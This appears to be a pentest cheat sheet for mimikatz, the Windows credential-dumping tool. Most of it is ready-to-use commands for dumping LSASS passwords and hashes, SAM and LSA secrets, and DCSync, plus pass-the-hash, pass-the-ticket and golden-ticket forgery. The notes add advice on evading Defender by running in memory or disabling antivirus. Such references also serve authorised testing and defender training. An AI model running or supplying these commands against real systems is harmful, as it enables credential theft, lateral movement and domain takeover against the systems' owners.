# Introduction
+ mimikatz is the legendary Windows credential extraction tool — reads passwords, hashes, PINs, and Kerberos tickets straight out of LSASS memory.
+ Runs as a separate .exe on a Windows host (or in-memory via PowerShell); needs SYSTEM / debug privileges for most features.
+ Feeds directly into pass-the-hash, pass-the-ticket, and DCSync workflows — nothing else extracts at this fidelity.

# Commands
1. **Start mimikatz and enable debug (requires SeDebugPrivilege / admin):**
```bash
$ mimikatz.exe
>> privilege::debug
>> exit
```

2. **Dump plaintext passwords and hashes from logon sessions (the classic combo):**
```bash
>> sekurlsa::logonpasswords
```

3. **Dump the local SAM database (local account hashes):**
```bash
>> lsadump::sam
```

4. **Dump LSA secrets (service passwords, cached domain creds, auto-logon):**
```bash
>> lsadump::secrets
```

5. **DCSync — pull any user's hash from the DC over the wire with replication rights:**
```bash
>> lsadump::dcsync /domain:corp.local /user:administrator
```
+ also works from Linux via impacket's `secretsdump.py -just-dc` when you have Domain Admin.

6. **Pass-the-hash / pass-the-ticket to a new process or session:**
```bash
>> sekurlsa::pth /user:admin /domain:corp.local /ntlm:<hash> /run:cmd.exe
>> kerberos::ptt ticket.kirbi
```

7. **Golden and silver tickets:**
```bash
>> kerberos::golden /user:fakeadmin /domain:corp.local /sid:S-1-5-21-... /krbtgt:<hash> /id:500 /ptt
```

## Options
+ *privilege::debug*  : request SeDebugPrivilege — needed before reading LSASS.
+ *sekurlsa::*        : memory-scanning module (logonpasswords, pth, tickets).
+ *lsadump::*         : registry / domain secrets (sam, secrets, dcsync, lsa).
+ *kerberos::*        : ticket management (ptt, golden, purge, list).
+ *token::*           : current process token manipulation (elevation, list).

## Notes
+ Windows tool — download from github.com/gentilkiwi/mimikatz; there is no apt/yay package.
+ From Linux, the equivalent dump is `impacket-secretsdump.py` or `nxc smb <ip> -u ... -p ... --sam/--lsa`.
+ Defender flags mimikatz instantly — the usual approach is in-memory PowerShell or disabling AV first.
+ `sekurlsa::ekeys` extracts AES/RC4 keys, useful for pass-the-key when NTLM is disabled.
+ Run from SYSTEM (e.g. via psexec) when admin rights alone are not enough to open LSASS.
